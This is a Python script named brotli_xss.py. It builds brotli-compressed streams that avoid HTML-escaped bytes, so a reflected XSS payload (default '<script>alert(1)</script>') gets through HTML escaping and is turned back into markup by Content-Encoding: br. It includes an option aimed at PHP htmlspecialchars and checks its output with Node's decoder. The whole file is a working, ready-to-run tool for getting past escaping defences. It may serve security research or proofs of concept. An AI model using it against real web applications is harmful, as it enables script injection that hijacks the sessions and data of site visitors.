#!/usr/bin/env python3
"""Minimal pure-Python brotli (RFC 7932) encoder that searches for a stream whose bytes avoid a
forbidden set (default: the HTML-escaped bytes < > " ' &), so an HTML payload survives an
HTML-escaping reflection and is turned back into markup by `Content-Encoding: br`.

Stream layout (one compressed meta-block, one command):
  WBITS | [optional empty metadata meta-block] | ISLAST=1 meta-block header |
  NBLTYPES{L,I,D}=1 | NPOSTFIX/NDIRECT | CMODE | NTREES{L,D}=1 |
  literal prefix code (complex or simple) | insert&copy code (simple, 1 symbol) | distance code (simple, 1 symbol) |
  command: insert-length extra bits, copy-length extra bits, literals.
The meta-block ends right after the literals, so the copy length and distance are never used.
Decoders ignore everything after the last meta-block, so trailing server HTML is harmless; leading bytes are not.

Usage:
  brotli_xss.py [--payload STR] [--avoid HEX] [--seed N] [--tries N] [--format url|hex|raw] [--no-verify] [--utf8]
Verification uses Node.js's zlib.brotliDecompressSync (Google's reference decoder) when available.
"""
import argparse, random, subprocess, sys, urllib.parse

# ---------------------------------------------------------------- bit writer (LSB-first, as in brotli)
class BitWriter:
    def __init__(self):
        self.bits = []
    def write(self, value, n):              # n bits of value, least significant bit first
        for i in range(n):
            self.bits.append((value >> i) & 1)
    def write_code(self, code, length):     # prefix codes are sent MSB-of-code first
        for i in reversed(range(length)):
            self.bits.append((code >> i) & 1)
    def align(self):                        # pad with zero bits (decoder requires zero padding)
        while len(self.bits) % 8:
            self.bits.append(0)
    def getbytes(self):
        self.align()
        return bytes(sum(b << i for i, b in enumerate(self.bits[k:k + 8])) for k in range(0, len(self.bits), 8))

# ---------------------------------------------------------------- prefix-code helpers
def canonical_codes(lengths):
    """lengths: {symbol: length>0} -> {symbol: code} (RFC 7932 3.2 / DEFLATE canonical order)."""
    maxlen = max(lengths.values())
    bl_count = [0] * (maxlen + 1)
    for l in lengths.values():
        bl_count[l] += 1
    code, next_code = 0, [0] * (maxlen + 2)
    for bits in range(1, maxlen + 1):
        code = (code + bl_count[bits - 1]) << 1
        next_code[bits] = code
    codes = {}
    for sym in sorted(lengths):
        l = lengths[sym]
        codes[sym] = next_code[l]
        next_code[l] += 1
    return codes

def random_complete_lengths(n, maxlen, rnd):
    """Random complete prefix code with n leaves and depth <= maxlen (list of depths)."""
    if n == 1:
        return [0]
    while True:
        leaves = [0]
        while len(leaves) < n:
            i = rnd.randrange(len(leaves))
            d = leaves.pop(i)
            leaves += [d + 1, d + 1]
        if max(leaves) <= maxlen:
            return leaves

def bitlen(x):
    return x.bit_length()

# ---------------------------------------------------------------- RFC 7932 tables
CODE_LENGTH_ORDER = [1, 2, 3, 4, 0, 5, 17, 6, 16, 7, 8, 9, 10, 11, 12, 13, 14, 15]
# Fixed code for code-length-code lengths 0..5, as (LSB-first bits, nbits) -- matches decoder's kCodeLengthPrefix tables.
CLCL_CODE = {0: (0, 2), 4: (1, 2), 3: (2, 2), 2: (3, 3), 1: (7, 4), 5: (15, 4)}
INSERT_TABLE = [(0, 0), (1, 0), (2, 0), (3, 0), (4, 0), (5, 0), (6, 1), (8, 1), (10, 2), (14, 2), (18, 3), (26, 3),
                (34, 4), (50, 4), (66, 5), (98, 5), (130, 6), (194, 7), (322, 8), (578, 9), (1090, 10), (2114, 12),
                (6210, 14), (22594, 24)]
COPY_TABLE = [(2, 0), (3, 0), (4, 0), (5, 0), (6, 0), (7, 0), (8, 0), (9, 0), (10, 1), (12, 1), (14, 2), (18, 2),
              (22, 3), (30, 3), (38, 4), (54, 4), (70, 5), (102, 5), (134, 6), (198, 7), (326, 8), (582, 9),
              (1094, 10), (2118, 24)]
# (insert cell, copy cell) -> base of the 64-symbol block in the insert-and-copy alphabet (non-implicit distance)
CELL_BASE = {(0, 0): 128, (0, 1): 192, (1, 0): 256, (1, 1): 320, (0, 2): 384, (2, 0): 448, (1, 2): 512, (2, 1): 576, (2, 2): 640}

def length_code(table, value):
    for code in reversed(range(len(table))):
        base, extra = table[code]
        if base <= value < base + (1 << extra):
            return code, value - base, extra
    raise ValueError(value)

def write_varlen_uint8_zero(w):            # VarLenUint8 value 0 (=> 1 block type / 1 tree)
    w.write(0, 1)

def write_wbits(w, wbits):
    if wbits == 16:
        w.write(0, 1)
    elif 18 <= wbits <= 24:
        w.write(1, 1); w.write(wbits - 17, 3)
    elif wbits == 17:
        w.write(1, 1); w.write(0, 3); w.write(0, 3)
    elif 10 <= wbits <= 15:
        w.write(1, 1); w.write(0, 3); w.write(wbits - 8, 3)
    else:
        raise ValueError(wbits)

def write_mlen(w, mlen):
    m = mlen - 1
    nibbles = max(4, (bitlen(m) + 3) // 4)
    if nibbles > 6:
        raise ValueError("meta-block too long")
    w.write(nibbles - 4, 2)
    w.write(m, nibbles * 4)

def write_simple_prefix_code(w, symbols, alphabet_bits, tree_select=0):
    """symbols in decoder order (val[0] is the short one for NSYM 3/4b). Returns {sym: (code, len)}."""
    n = len(symbols)
    w.write(1, 2)                           # HSKIP == 1 -> simple prefix code
    w.write(n - 1, 2)
    for s in symbols:
        w.write(s, alphabet_bits)
    if n == 4:
        w.write(tree_select, 1)
    if n == 1:
        return {symbols[0]: (0, 0)}
    if n == 2:
        lengths = {symbols[0]: 1, symbols[1]: 1}
    elif n == 3:
        lengths = {symbols[0]: 1, symbols[1]: 2, symbols[2]: 2}
    elif tree_select == 0:
        lengths = {s: 2 for s in symbols}
    else:
        lengths = {symbols[0]: 1, symbols[1]: 2, symbols[2]: 3, symbols[3]: 3}
    codes = canonical_codes(lengths)
    return {s: (codes[s], lengths[s]) for s in symbols}

def zero_run_tokens(reps):
    """Port of brotli's BrotliWriteHuffmanTreeRepetitionsZeros: list of (code_length_symbol, extra)."""
    out = []
    if reps == 11:
        out.append((0, 0)); reps -= 1
    if reps < 3:
        out += [(0, 0)] * reps
    else:
        reps -= 3
        run = []
        while True:
            run.append((17, reps & 7))
            reps >>= 3
            if reps == 0:
                break
            reps -= 1
        out += list(reversed(run))
    return out

def write_complex_prefix_code(w, lengths, rnd):
    """lengths: {symbol: len} (complete code). Returns {sym: (code, len)} or None if this random variant is invalid."""
    max_sym = max(lengths)
    tokens, prev_zero = [], 0               # (code-length symbol, extra bits)
    for s in range(max_sym + 1):
        l = lengths.get(s, 0)
        if l == 0:
            prev_zero += 1
            continue
        if prev_zero:
            tokens += zero_run_tokens(prev_zero); prev_zero = 0
        tokens.append((l, 0))
    used = sorted({t for t, _ in tokens})
    if len(used) < 2:
        return None
    cl_lengths = dict(zip(used, (lambda L: (rnd.shuffle(L), L)[1])(random_complete_lengths(len(used), 5, rnd))))
    # HSKIP: number of leading code-length-code entries omitted (must be zero-length)
    hskip = rnd.choice([h for h in (0, 2, 3) if all(cl_lengths.get(CODE_LENGTH_ORDER[i], 0) == 0 for i in range(h))])
    w.write(hskip, 2)
    space = 32
    for idx in range(hskip, 18):
        v = cl_lengths.get(CODE_LENGTH_ORDER[idx], 0)
        bits, nbits = CLCL_CODE[v]
        w.write(bits, nbits)
        if v:
            space -= 32 >> v
            if space == 0:
                break
    cl_codes = canonical_codes(cl_lengths)
    for sym, extra in tokens:
        w.write_code(cl_codes[sym], cl_lengths[sym])
        if sym == 17:
            w.write(extra, 3)
    codes = canonical_codes(lengths)
    return {s: (codes[s], lengths[s]) for s in lengths}

# ---------------------------------------------------------------- encoder
def encode(payload, rnd):
    w = BitWriter()
    wbits = rnd.choice([16, 17, 18, 19, 20, 21, 22, 23, 24, 10, 11, 12, 13, 14, 15])
    write_wbits(w, wbits)
    if rnd.random() < 0.3:                  # empty metadata meta-block: re-aligns data to a byte boundary
        w.write(0, 1)                       # ISLAST = 0
        w.write(3, 2)                       # MNIBBLES = 0 -> metadata
        w.write(0, 1)                       # reserved
        w.write(0, 2)                       # MSKIPBYTES = 0 -> MSKIPLEN = 0
        w.align()
    w.write(1, 1)                           # ISLAST
    w.write(0, 1)                           # ISLASTEMPTY
    write_mlen(w, len(payload))
    for _ in range(3):                      # NBLTYPESL, NBLTYPESI, NBLTYPESD = 1
        write_varlen_uint8_zero(w)
    npostfix, ndirect_code = rnd.randrange(4), rnd.randrange(16)
    w.write(npostfix, 2); w.write(ndirect_code, 4)
    ndirect = ndirect_code << npostfix
    w.write(rnd.randrange(4), 2)            # CMODE for the single literal block type
    write_varlen_uint8_zero(w)              # NTREESL = 1
    write_varlen_uint8_zero(w)              # NTREESD = 1
    # literal prefix code
    syms = sorted(set(payload))
    if len(syms) <= 4 and rnd.random() < 0.5:
        order = syms[:]; rnd.shuffle(order)
        ts = rnd.randrange(2) if len(order) == 4 else 0
        lit = write_simple_prefix_code(w, order, 8, ts)
    else:
        depths = random_complete_lengths(len(syms), 15, rnd); rnd.shuffle(depths)
        lit = write_complex_prefix_code(w, dict(zip(syms, depths)), rnd)
        if lit is None:
            return None
    # insert-and-copy code: one symbol whose insert length covers the whole payload
    icode, iextra_val, iextra_bits = length_code(INSERT_TABLE, len(payload))
    icell = icode >> 3
    ccell = rnd.choice([c for c in (0, 1, 2) if (icell, c) in CELL_BASE])
    ccode = ccell * 8 + rnd.randrange(8)
    cmd = CELL_BASE[(icell, ccell)] + ((icode & 7) << 3) + (ccode & 7)
    write_simple_prefix_code(w, [cmd], 10)
    # distance code: one arbitrary (never used) symbol
    dist_max = 16 + ndirect + (24 << (npostfix + 1))
    write_simple_prefix_code(w, [rnd.randrange(dist_max)], bitlen(dist_max - 1))
    # the command: insert extra, copy extra, literals
    w.write(iextra_val, iextra_bits)
    _, cextra_bits = COPY_TABLE[ccode]
    w.write(rnd.randrange(1 << cextra_bits) if cextra_bits else 0, cextra_bits)
    for b in payload:
        code, length = lit[b]
        w.write_code(code, length)
    return w.getbytes()

def node_decode(data):
    js = "const z=require('zlib');let d=Buffer.alloc(0);process.stdin.on('data',c=>d=Buffer.concat([d,c]));" \
         "process.stdin.on('end',()=>{try{process.stdout.write(z.brotliDecompressSync(d))}catch(e){process.stderr.write(String(e));process.exit(3)}})"
    r = subprocess.run(["node", "-e", js], input=data, capture_output=True)
    return r.stdout if r.returncode == 0 else None

def main():
    ap = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("--payload", default="<script>alert(1)</script>")
    ap.add_argument("--avoid", default=b'<>"\'&'.hex(), help="hex bytes that must not appear (default: 3c3e222726)")
    ap.add_argument("--seed", type=int, default=None)
    ap.add_argument("--tries", type=int, default=200000)
    ap.add_argument("--format", choices=["url", "hex", "raw"], default="url")
    ap.add_argument("--no-verify", action="store_true")
    ap.add_argument("--utf8", action="store_true", help="also require the stream to be valid UTF-8 (survives PHP htmlspecialchars ENT_SUBSTITUTE)")
    a = ap.parse_args()
    payload, avoid = a.payload.encode("latin-1"), set(bytes.fromhex(a.avoid))
    rnd = random.Random(a.seed)
    for attempt in range(1, a.tries + 1):
        s = encode(payload, rnd)
        if s is None or set(s) & avoid:
            continue
        if a.utf8:
            try:
                s.decode("utf-8")
            except UnicodeDecodeError:
                continue
        if not a.no_verify:
            dec = node_decode(s)
            if dec != payload:
                sys.stderr.write(f"attempt {attempt}: reference decoder mismatch ({dec!r}); continuing\n")
                continue
        sys.stderr.write(f"found after {attempt} attempts: {len(s)} bytes, avoided {sorted(avoid)}"
                         f"{'' if a.no_verify else ', verified with Node brotliDecompressSync'}\n")
        out = {"url": lambda: urllib.parse.quote(s, safe="").encode(), "hex": lambda: s.hex().encode(), "raw": lambda: s}[a.format]()
        sys.stdout.buffer.write(out + (b"" if a.format == "raw" else b"\n"))
        return
    sys.exit("no stream found; widen the allowed byte set or raise --tries")

if __name__ == "__main__":
    main()
